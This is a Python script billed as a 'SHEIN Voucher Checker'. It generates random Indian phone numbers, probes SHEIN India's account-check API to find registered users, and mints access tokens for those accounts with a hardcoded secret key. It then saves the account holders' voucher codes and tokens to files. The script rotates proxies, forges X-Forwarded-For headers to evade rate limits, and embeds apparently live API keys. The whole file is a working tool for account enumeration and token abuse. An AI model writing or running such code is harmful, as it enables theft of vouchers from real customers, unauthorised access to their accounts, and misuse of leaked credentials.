print("Hello, World!")
#!/usr/bin/env python3
# SHEIN Voucher Checker - Licensed Version

import requests
import random
import json
import time
import os
import threading
import logging
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

# Thread lock for safe file writing
voucher_lock = threading.Lock()
VOUCHER_FILE = "vouchers.txt"

# ==================== LOGGING ====================
logging.basicConfig(
    format="%(asctime)s - %(levelname)s - %(message)s", 
    level=logging.INFO, 
    datefmt='%H:%M:%S'
)
logger = logging.getLogger(__name__)

# ==================== COLORS ====================
class Colors:
    GREEN = '\033[92m'
    RED = '\033[91m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

# ==================== CONFIG ====================
PROXY_FILE = "proxies.txt"
TOKEN_FILE = "tokens.txt"
OUTPUT_FILE = "vouchers.txt"
SECRET_KEY = "3LFcKwBTXcsMzO5LaUbNYoyMSpt7M3RP5dW9ifWffzg"

# ==================== WEBSHARE API CONFIG ====================
WEBSHARE_API_KEY = "q3omjs0md7r11xtxxhpsv5icm733fuuxlh65hgbh"
WEBSHARE_API_URL = "https://proxy.webshare.io/api/v2/proxy/list/"
PROXY_REFRESH_INTERVAL = 300

# ==================== API ENDPOINTS ====================
USER_API_URL = "https://g5creator.xg5.in/api/v1/user"

# API Headers for the user API
USER_API_HEADERS = {
    'User-Agent': "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36",
    'Accept-Encoding': "gzip, deflate, br, zstd",
    'sec-ch-ua-platform': "\"Windows\"",
    'sec-ch-ua': "\"Not:A-Brand\";v=\"99\", \"Google Chrome\";v=\"145\", \"Chromium\";v=\"145\"",
    'content-type': "application/json",
    'sec-ch-ua-mobile': "?0",
    'origin': "https://sheinverse.galleri5.com",
    'sec-fetch-site': "cross-site",
    'sec-fetch-mode': "cors",
    'sec-fetch-dest': "empty",
    'referer': "https://sheinverse.galleri5.com/",
    'accept-language': "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7,hi;q=0.6",
    'priority': "u=1, i"
}

def now():
    return datetime.now().strftime("%I:%M:%S %p")

def save_voucher_safe(phone: str, code: str, amount):
    """Thread-safe voucher saving with duplicate check"""
    line = f"{phone} | {code} | {amount}\n"

    with voucher_lock:
        if not os.path.exists(VOUCHER_FILE):
            with open(VOUCHER_FILE, "w", encoding="utf-8") as f:
                f.write("")

        with open(VOUCHER_FILE, "r", encoding="utf-8") as f:
            existing = f.read()

        if code in existing:
            print(f"[{now()}] {Colors.YELLOW}⚠️ DUPLICATE VOUCHER SKIPPED → {code}{Colors.RESET}")
            return

        with open(VOUCHER_FILE, "a", encoding="utf-8") as f:
            f.write(line)

        print(f"[{now()}] {Colors.GREEN}🎟️ VOUCHER SAVED → {code} | ₹{amount}{Colors.RESET}")

def fetch_webshare_proxies():
    """Fetch proxies from Webshare API"""
    try:
        headers = {"Authorization": f"Token {WEBSHARE_API_KEY}"}
        params = {"mode": "direct", "page": 1, "page_size": 25, "country_code__in": "IN"}
        
        print(f"{Colors.CYAN}🌐 Fetching Indian proxies from Webshare...{Colors.RESET}")
        response = requests.get(WEBSHARE_API_URL, headers=headers, params=params, timeout=30)
        
        if response.status_code == 200:
            data = response.json()
            proxies = []
            for proxy in data.get("results", []):
                proxy_str = f"{proxy.get('username')}:{proxy.get('password')}@{proxy.get('proxy_address')}:{proxy.get('port')}"
                proxies.append(proxy_str)
            
            if proxies:
                print(f"{Colors.GREEN}✅ Successfully fetched {len(proxies)} Indian proxies{Colors.RESET}")
                return proxies
        
        print(f"{Colors.YELLOW}⚠️ No Indian proxies found, trying any location...{Colors.RESET}")
        params.pop("country_code__in")
        response = requests.get(WEBSHARE_API_URL, headers=headers, params=params, timeout=30)
        
        if response.status_code == 200:
            data = response.json()
            proxies = []
            for proxy in data.get("results", []):
                proxy_str = f"{proxy.get('username')}:{proxy.get('password')}@{proxy.get('proxy_address')}:{proxy.get('port')}"
                proxies.append(proxy_str)
                print(f"{Colors.CYAN}📍 Proxy: {proxy.get('proxy_address')} ({proxy.get('country_code', 'Unknown')}){Colors.RESET}")
            
            print(f"{Colors.GREEN}✅ Successfully fetched {len(proxies)} proxies{Colors.RESET}")
            return proxies
            
    except Exception as e:
        print(f"{Colors.RED}❌ Error fetching proxies: {str(e)}{Colors.RESET}")
    
    return load_local_proxies()

def load_local_proxies():
    """Load proxies from local file as fallback"""
    if os.path.exists(PROXY_FILE):
        with open(PROXY_FILE, "r") as f:
            proxies = [line.strip() for line in f if line.strip() and not line.startswith('#')]
        if proxies:
            print(f"{Colors.GREEN}✅ Loaded {len(proxies)} proxies from {PROXY_FILE}{Colors.RESET}")
            return proxies
    
    print(f"{Colors.YELLOW}⚠️ No proxies available. Running without proxies.{Colors.RESET}")
    return []

def get_formatted_proxy(proxy_str):
    if not proxy_str:
        return None
    return {
        "http": f"http://{proxy_str}",
        "https": f"http://{proxy_str}",
    }

def save_token_to_file(token, phone):
    """Save token to tokens.txt file"""
    try:
        with open(TOKEN_FILE, "a", encoding="utf-8") as f:
            f.write(f"{token}\n")
        print(f"[{now()}] {Colors.CYAN}💾 Token saved to {TOKEN_FILE}{Colors.RESET}")
        return True
    except Exception as e:
        print(f"{Colors.RED}❌ Error saving token: {str(e)}{Colors.RESET}")
        return False

def check_user_api_with_token(token):
    """Check the user API with a token to extract voucher"""
    try:
        headers = USER_API_HEADERS.copy()
        headers['authorization'] = f"Bearer {token}"
        
        response = requests.get(USER_API_URL, headers=headers, timeout=10)
        
        if response.status_code == 200:
            data = response.json()
            
            if data.get("message") == "Profile fetched successfully":
                user_data = data.get("user_data", {})
                phone = user_data.get("phone_number", "Unknown")
                
                # Check for voucher_data field
                voucher_data = user_data.get("voucher_data", {})
                if voucher_data and voucher_data.get("voucher_code"):
                    voucher_info = {
                        "phone": phone,
                        "code": voucher_data.get("voucher_code"),
                        "amount": voucher_data.get("voucher_amount"),
                        "status": voucher_data.get("status"),
                        "expiry": voucher_data.get("expiry_date"),
                        "min_purchase": voucher_data.get("min_purchase_amount"),
                        "source": "api_check"
                    }
                    save_voucher_safe(
                        voucher_info["phone"],
                        voucher_info["code"],
                        voucher_info["amount"]
                    )
                    return True, voucher_info
                
                # Check vouchers array
                vouchers = user_data.get("vouchers", [])
                for voucher in vouchers:
                    if voucher.get("voucher_code"):
                        voucher_info = {
                            "phone": phone,
                            "code": voucher.get("voucher_code"),
                            "amount": voucher.get("voucher_amount"),
                            "status": voucher.get("status"),
                            "expiry": voucher.get("expiry_date"),
                            "source": "api_check"
                        }
                        save_voucher_safe(
                            voucher_info["phone"],
                            voucher_info["code"],
                            voucher_info["amount"]
                        )
                        return True, voucher_info
                        
        return False, None
    except Exception as e:
        print(f"{Colors.RED}❌ Error checking user API: {str(e)}{Colors.RESET}")
        return False, None

# ==================== ENCRYPTED ID FETCHER - FIXED VERSION ====================
class EncryptedIdFetcher:
    def __init__(self):
        self.session = requests.Session()
        
        retry_strategy = Retry(
            total=3, 
            backoff_factor=0.5, 
            status_forcelist=[500, 502, 503, 504],
        )

        adapter = HTTPAdapter(
            pool_connections=50, 
            pool_maxsize=50,
            max_retries=retry_strategy
        )
        
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)

    def get_random_ip(self):
        """Generate random IP address for X-Forwarded-For header."""
        return ".".join(str(random.randint(1, 254)) for _ in range(4))

    def extract_access_token(self, token_data):
        """Extract access token from response."""
        if not token_data:
            return None
        if isinstance(token_data, dict):
            for key in ['access_token', 'accessToken', 'token']:
                if key in token_data and token_data[key]:
                    return token_data[key]
            if 'data' in token_data and isinstance(token_data['data'], dict):
                for key in ['access_token', 'accessToken', 'token']:
                    if key in token_data['data'] and token_data['data'][key]:
                        return token_data['data'][key]
        return None

    def get_client_token(self, proxy_dict):
        """Get SHEIN client token."""
        url = "https://api.sheinindia.in/uaas/jwt/token/client"
        headers = {
            'Client_type': 'Android/29', 
            'Accept': 'application/json', 
            'Client_version': '1.0.8',
            'User-Agent': 'Android', 
            'X-Tenant-Id': 'SHEIN', 
            'Ad_id': '968777a5-36e1-42a8-9aad-3dc36c3f77b2',
            'X-Tenant': 'B2C', 
            'Content-Type': 'application/x-www-form-urlencoded', 
            'Host': 'api.sheinindia.in',
            'Connection': 'Keep-Alive', 
            'Accept-Encoding': 'gzip', 
            'X-Forwarded-For': self.get_random_ip()
        }
        data = "grantType=client_credentials&clientName=trusted_client&clientSecret=secret"

        try:
            response = self.session.post(url, headers=headers, data=data, proxies=proxy_dict, timeout=15)
            if response.status_code == 200:
                return response.json()
            else:
                print(f"{Colors.YELLOW}⚠️ Client token failed: {response.status_code}{Colors.RESET}")
                print(f"{Colors.CYAN}Response: {response.text[:100]}{Colors.RESET}")
                return None
        except Exception as e:
            print(f"{Colors.YELLOW}⚠️ Error getting client token: {str(e)[:50]}{Colors.RESET}")
            return None

    def check_shein_account(self, client_token, phone_number, proxy_dict):
        """Check SHEIN account and get encryptedId."""
        url = "https://api.sheinindia.in/uaas/accountCheck"
        headers = {
            'Authorization': f'Bearer {client_token}', 
            'Requestid': 'account_check', 
            'X-Tenant': 'B2C',
            'Accept': 'application/json', 
            'User-Agent': 'Android', 
            'Client_type': 'Android/29',
            'Client_version': '1.0.8', 
            'X-Tenant-Id': 'SHEIN', 
            'Ad_id': '968777a5-36e1-42a8-9aad-3dc36c3f77b2',
            'Content-Type': 'application/x-www-form-urlencoded', 
            'Host': 'api.sheinindia.in',
            'Connection': 'Keep-Alive', 
            'Accept-Encoding': 'gzip', 
            'X-Forwarded-For': self.get_random_ip()
        }
        params = {
            'client_type': 'Android/29',
            'client_version': '1.0.8'
        }
        data = f'mobileNumber={phone_number}'
        
        try:
            response = self.session.post(url, headers=headers, params=params, data=data, proxies=proxy_dict, timeout=10)
            
            if response.status_code == 200:
                return response.json()
            elif response.status_code == 404:
                return None
            else:
                print(f"{Colors.YELLOW}⚠️ Account check failed: {response.status_code}{Colors.RESET}")
                print(f"{Colors.CYAN}Response: {response.text[:100]}{Colors.RESET}")
                return None
        except Exception as e:
            print(f"{Colors.YELLOW}⚠️ Error checking account: {str(e)[:50]}{Colors.RESET}")
            return None

    def get_encrypted_id(self, phone_number, proxy_dict):
        """Get encryptedId from SHEIN API."""
        try:
            # Step 1: Get client token
            client_token_data = self.get_client_token(proxy_dict)
            if not client_token_data:
                print(f"{Colors.YELLOW}⚠️ Failed to get client token{Colors.RESET}")
                return None

            client_token = self.extract_access_token(client_token_data)
            if not client_token:
                print(f"{Colors.YELLOW}⚠️ No access token in client response{Colors.RESET}")
                return None

            # Small delay
            time.sleep(random.uniform(0.1, 0.3))

            # Step 2: Check account to get encrypted ID
            account_data = self.check_shein_account(client_token, phone_number, proxy_dict)

            if account_data and isinstance(account_data, dict):
                # Try different response formats to find encrypted ID
                if 'data' in account_data and isinstance(account_data['data'], dict):
                    if 'encryptedId' in account_data['data']:
                        return account_data['data']['encryptedId']
                
                if 'result' in account_data and isinstance(account_data['result'], dict):
                    if 'encryptedId' in account_data['result']:
                        return account_data['result']['encryptedId']
                
                if 'encryptedId' in account_data:
                    return account_data['encryptedId']
                
                # Check if account exists but response format different
                if account_data.get('code') == 200 or account_data.get('success') is True:
                    print(f"{Colors.GREEN}✅ Account exists but response format unknown{Colors.RESET}")
                    # Try to get any ID-like field
                    for key in account_data.keys():
                        if 'id' in key.lower() and isinstance(account_data[key], str):
                            return account_data[key]
                
                print(f"{Colors.YELLOW}⚠️ No encrypted ID found in response{Colors.RESET}")
                print(f"{Colors.CYAN}Response keys: {list(account_data.keys())}{Colors.RESET}")
                
        except Exception as e:
            print(f"{Colors.RED}❌ Error in get_encrypted_id: {str(e)[:50]}{Colors.RESET}")
        
        return None

    def get_creator_token(self, phone_number, encrypted_id, proxy_dict):
        """Get creator access token."""
        url = "https://shein-creator-backend-151437891745.asia-south1.run.app/api/v1/auth/generate-token"
        headers = {
            'Accept': 'application/json', 
            'User-Agent': 'Android', 
            'Client_type': 'Android/29',
            'Client_version': '1.0.8', 
            'X-Tenant-Id': 'SHEIN', 
            'Ad_id': '4d9bbb2c54af468f8130b96dac93362d',
            'Content-Type': 'application/json; charset=UTF-8', 
            'Host': 'shein-creator-backend-151437891745.asia-south1.run.app',
            'Connection': 'Keep-Alive', 
            'Accept-Encoding': 'gzip', 
            'X-Forwarded-For': self.get_random_ip()
        }
        
        data = {
            "client_type": "Android/29", 
            "client_version": "1.0.8", 
            "gender": "male",
            "phone_number": phone_number,
            "secret_key": SECRET_KEY,
            "user_id": encrypted_id, 
            "user_name": "CLI_User"
        }
        
        try:
            response = self.session.post(url, json=data, headers=headers, proxies=proxy_dict, timeout=10)
            
            if response.status_code == 200:
                result = response.json()
                token = self.extract_access_token(result)
                if token:
                    return token
                else:
                    print(f"{Colors.YELLOW}⚠️ No token in creator response{Colors.RESET}")
                    print(f"{Colors.CYAN}Response: {json.dumps(result)[:200]}{Colors.RESET}")
            else:
                print(f"{Colors.YELLOW}⚠️ Creator token failed: {response.status_code}{Colors.RESET}")
                print(f"{Colors.CYAN}Response: {response.text[:100]}{Colors.RESET}")
            
            return None
        except Exception as e:
            print(f"{Colors.YELLOW}⚠️ Error getting creator token: {str(e)[:50]}{Colors.RESET}")
            return None

# ==================== MAIN CLASS ====================
class SheinCliFetcher:
    def __init__(self):
        self.encrypted_fetcher = EncryptedIdFetcher()
        
        self.checked = 0
        self.found = 0
        self.registered = 0
        self.tokens_saved = 0
        
        # Initialize proxy management
        self.proxies = []
        self.last_proxy_refresh = 0
        self.proxy_failures = 0
        self.max_failures = 3
        self.refresh_proxies()

    def refresh_proxies(self):
        """Refresh proxy list from Webshare API"""
        current_time = time.time()
        
        should_refresh = (
            not self.proxies or
            current_time - self.last_proxy_refresh > PROXY_REFRESH_INTERVAL or
            self.proxy_failures >= self.max_failures
        )
        
        if should_refresh:
            print(f"\n{Colors.CYAN}🔄 Refreshing proxy list...{Colors.RESET}")
            new_proxies = fetch_webshare_proxies()
            
            if new_proxies:
                self.proxies = new_proxies
                self.last_proxy_refresh = current_time
                self.proxy_failures = 0
                print(f"{Colors.GREEN}✅ Active proxies: {len(self.proxies)}{Colors.RESET}\n")
            else:
                self.proxy_failures += 1

    def generate_indian_numbers(self, count):
        """Generate Indian phone numbers (starting with 6,7,8,9)"""
        prefixes = ['6', '7', '8', '9']
        return [random.choice(prefixes) + ''.join(random.choices('0123456789', k=9)) for _ in range(count)]

    def process_single_number(self, phone, use_proxy=True):
        """Process a single phone number"""
        self.refresh_proxies()
        
        current_proxy_str = random.choice(self.proxies) if (self.proxies and use_proxy) else None
        proxy_dict = get_formatted_proxy(current_proxy_str)
        proxy_display = current_proxy_str.split('@')[-1] if current_proxy_str else "LOCAL"
        
        print(f"[{now()}] {Colors.BLUE}📱 CHECKING: {phone} | Via: {proxy_display[:20]}{Colors.RESET}")

        # STEP 1: Get encrypted ID
        print(f"[{now()}] {Colors.CYAN}🔑 Fetching encrypted ID...{Colors.RESET}")
        encrypted_id = self.encrypted_fetcher.get_encrypted_id(phone, proxy_dict)
        
        if not encrypted_id:
            print(f"[{now()}] {Colors.RED}❌ NOT REGISTERED (no encrypted ID): {phone}{Colors.RESET}")
            return {"status": "not_registered", "phone": phone}
        
        print(f"[{now()}] {Colors.GREEN}✅ Encrypted ID found: {encrypted_id[:20]}...{Colors.RESET}")
        
        # STEP 2: Get creator token using encrypted ID
        print(f"[{now()}] {Colors.CYAN}🔑 Generating creator token...{Colors.RESET}")
        token = self.encrypted_fetcher.get_creator_token(phone, encrypted_id, proxy_dict)
        
        if not token:
            print(f"[{now()}] {Colors.RED}❌ TOKEN GENERATION FAILED: {phone}{Colors.RESET}")
            return {"status": "token_failed", "phone": phone}
        
        # STEP 3: Save token
        save_token_to_file(token, phone)
        self.tokens_saved += 1
        
        # STEP 4: Check for vouchers
        found, voucher = check_user_api_with_token(token)
        if found:
            self.found += 1
            print(f"[{now()}] {Colors.GREEN}🎉 VOUCHER FOUND FOR {phone}!{Colors.RESET}")
        
        self.registered += 1
        print(f"[{now()}] {Colors.GREEN}✅ SUCCESS: {phone}{Colors.RESET}")
        
        return {"status": "registered", "phone": phone, "token": token}

    def check_single_manual(self):
        """Manual number verification"""
        print(f"\n{Colors.BOLD}{Colors.BLUE}="*60)
        print("MANUAL NUMBER VERIFICATION")
        print("="*60 + f"{Colors.RESET}")
        
        while True:
            phone = input("\nEnter 10-digit Indian number to verify (or 'skip'): ").strip()
            if phone.lower() == 'skip': return False
            if phone.isdigit() and len(phone) == 10: break
            print(f"{Colors.RED}❌ Invalid number! Must be 10 digits.{Colors.RESET}")
        
        self.process_single_number(phone)
        return True

    def run_batch_mode(self):
        """Batch checking mode"""
        print(f"\n{Colors.BOLD}{Colors.BLUE}="*60)
        print("BATCH CHECKING")
        print("="*60 + f"{Colors.RESET}")
        
        try:
            threads = int(input(f"\n{Colors.YELLOW}Threads (1-200): {Colors.RESET}") or "5")
            batch = int(input(f"{Colors.YELLOW}Numbers per batch: {Colors.RESET}") or "20")
        except ValueError:
            print(f"{Colors.RED}Invalid input, using defaults.{Colors.RESET}")
            threads, batch = 5, 20
        
        print(f"\n{Colors.BOLD}🚀 Starting batch check with {threads} threads{Colors.RESET}")
        print(f"{Colors.RED}Press Ctrl+C to stop\n{Colors.RESET}")
        
        try:
            batch_count = 0
            registered_numbers = []
            
            while True:
                batch_count += 1
                print(f"\n{Colors.BOLD}{Colors.CYAN}📦 Batch #{batch_count}{Colors.RESET}")
                
                numbers = self.generate_indian_numbers(batch)
                batch_registered = 0
                
                with ThreadPoolExecutor(max_workers=threads) as executor:
                    future_to_phone = {executor.submit(self.process_single_number, num): num for num in numbers}
                    
                    for future in as_completed(future_to_phone):
                        self.checked += 1
                        try:
                            result = future.result()
                            if result and result.get("status") == "registered":
                                batch_registered += 1
                                registered_numbers.append(result.get("phone"))
                        except Exception as e:
                            print(f"{Colors.RED}❌ Thread error: {str(e)[:50]}{Colors.RESET}")

                print(f"\n{Colors.BOLD}Batch #{batch_count} Summary:{Colors.RESET}")
                print(f"  ✅ Registered: {Colors.GREEN}{batch_registered}{Colors.RESET}")
                print(f"  🎯 Vouchers found: {Colors.GREEN}{self.found}{Colors.RESET}")
                print(f"  💾 Tokens saved: {self.tokens_saved}")
                print(f"  📊 Total checked: {self.checked}")
                
                if registered_numbers:
                    print(f"  📱 Registered numbers: {', '.join(registered_numbers[-5:])}")
                
                time.sleep(3)
                
        except KeyboardInterrupt:
            print(f"\n\n{Colors.RED}🛑 Stopped by user{Colors.RESET}")

    def check_existing_tokens(self):
        """Check all tokens in tokens.txt against the user API"""
        if not os.path.exists(TOKEN_FILE):
            print(f"{Colors.YELLOW}⚠️ No {TOKEN_FILE} found{Colors.RESET}")
            return
        
        print(f"\n{Colors.BOLD}{Colors.BLUE}="*60)
        print("CHECKING EXISTING TOKENS")
        print("="*60 + f"{Colors.RESET}")
        
        with open(TOKEN_FILE, "r", encoding="utf-8") as f:
            tokens = [line.strip() for line in f if line.strip()]
        
        seen = set()
        unique_tokens = []
        for token in tokens:
            if token not in seen:
                seen.add(token)
                unique_tokens.append(token)
        
        print(f"📋 Found {len(tokens)} tokens ({len(unique_tokens)} unique) to check\n")
        
        vouchers_found = 0
        for i, token in enumerate(unique_tokens, 1):
            print(f"[{now()}] {Colors.BLUE}🔍 Checking token {i}/{len(unique_tokens)}{Colors.RESET}")
            found, voucher = check_user_api_with_token(token)
            if found:
                vouchers_found += 1
                print(f"{Colors.GREEN}✅ Voucher #{vouchers_found} found!{Colors.RESET}")
            time.sleep(0.5)
        
        print(f"\n{Colors.GREEN}✅ Done! Found {vouchers_found} vouchers{Colors.RESET}")

    def show_stats(self):
        """Show current statistics"""
        print(f"\n{Colors.BOLD}{Colors.CYAN}📊 Current Statistics:{Colors.RESET}")
        print(f"  ✅ Registered: {self.registered}")
        print(f"  💾 Tokens saved: {self.tokens_saved}")
        print(f"  🎉 Vouchers found: {Colors.GREEN}{self.found}{Colors.RESET}")
        print(f"  📊 Total checked: {self.checked}")

# ==================== MAIN FUNCTION ====================
def main():
    print(f"{Colors.BOLD}{Colors.MAGENTA}="*60)
    print("     SHEIN VOUCHER CHECKER - LICENSED")
    print("="*60 + f"{Colors.RESET}")
    
    print(f"{Colors.GREEN}✅ Access granted! Starting tool...{Colors.RESET}\n")
    
    fetcher = SheinCliFetcher()
    
    if fetcher.proxies:
        print(f"{Colors.GREEN}✅ Proxy system ready with {len(fetcher.proxies)} proxies{Colors.RESET}")
    
    while True:
        print(f"\n{Colors.BOLD}{Colors.YELLOW}MENU:{Colors.RESET}")
        print("1. 🔍 Check single number")
        print("2. 📦 Batch check numbers")
        print("3. 🔑 Check existing tokens in tokens.txt")
        print("4. 📊 Show statistics")
        print("5. 🚪 Exit")
        
        choice = input(f"\n{Colors.CYAN}Enter your choice (1-5): {Colors.RESET}").strip()
        
        if choice == '1':
            fetcher.check_single_manual()
        elif choice == '2':
            fetcher.run_batch_mode()
        elif choice == '3':
            fetcher.check_existing_tokens()
        elif choice == '4':
            fetcher.show_stats()
        else:
            print(f"{Colors.YELLOW}👋 Goodbye!{Colors.RESET}")
            break
        
        print(f"\n{Colors.CYAN}Press Enter to continue...{Colors.RESET}")
        input()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Colors.RED}👋 Goodbye!{Colors.RESET}")